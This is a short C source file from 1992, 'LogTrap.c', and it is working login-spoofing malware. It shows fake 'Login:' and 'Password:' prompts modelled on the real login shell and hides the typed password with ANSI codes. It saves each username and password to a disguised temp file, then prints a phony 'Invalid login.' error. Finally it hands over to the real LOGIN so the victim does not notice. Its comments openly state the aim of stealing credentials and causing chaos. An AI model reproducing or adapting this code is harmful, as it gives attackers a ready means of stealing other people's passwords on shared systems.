/*
    LogTrap.c
        (c) 1992 by Joculator inc., no rights reserved (or respected).
            Rubber cell #182
            Arkham Asylum
            Gotham City

        Captures first login attempt by a user, to file (*szKeepFile),
    then give phony error (*szPhonyError) and call real login shell
    (*aszRealShell []). For the express purpose of promoting glorious
    world chaos.
*/

#include <stdio.h>
#include <stdlib.h>
#include <process.h>

#define TRUE 1
#define MAX_BUFFER 256
#define ECHO 0
#define NOECHO 1
#define NEWLINE "\n"
#define ANSI_CLS "\x1b[2J"
#define ANSI_NOECHO "\x1b[8m                                        \x1b[40D"
#define ANSI_ECHO "\x1b[0m"

struct
    {
     char
        *szPrompt,
        fNoEcho;
    } *ptPrompts,
      Prompts [] =  /* Prompts patterned after real login shell. */
        {
      /* [Prompt string], [ECHO | NOECHO] */
         "Login: "      , ECHO,
         "Password: "   , NOECHO,
         NULL
        };

char
    *szPhonyError = "Invalid login.\n",    /* Error patterned after LOGIN. */
    *aszRealShell [] =  /* Command to call real LOGIN. */
        {
         "LOGIN",
          /* list parameters (if any) here */
          NULL
         },
    *szKeepFile = "~tmp0167.tmp",   /* Save booty in... */
    szWorkBuffer [MAX_BUFFER];

void
    main (void);

void main (void)
{
    FILE
        *OutStream;

    /* Cover our tracks. */
    printf (ANSI_CLS);
    /* Prompt for and save user information. */
    for (ptPrompts = Prompts; ptPrompts->szPrompt; ptPrompts++)
        {
         printf (ptPrompts->szPrompt);
         if (ptPrompts->fNoEcho)
            printf (ANSI_NOECHO);
         fgets (szWorkBuffer, MAX_BUFFER, stdin);
         if (ptPrompts->fNoEcho)
             printf (ANSI_ECHO);
         /* If file error, ignore it but, don't try to write to file. */
         if (OutStream = fopen (szKeepFile, "a"))
            {
             fputs (ptPrompts->szPrompt, OutStream);
             fputs (szWorkBuffer, OutStream);
            }
         fclose (OutStream);
        }
    /* Stick tongue out, Naaaa... */
    printf (szPhonyError);
    /* Commit process suicide by running LOGIN shell on top of our process. */
    /* It should not return (unlike a bad check). */
    execvp (aszRealShell [0], &aszRealShell [1]);
    /* if execvp () (it got to this point?), lock system. */
    while (TRUE);
}
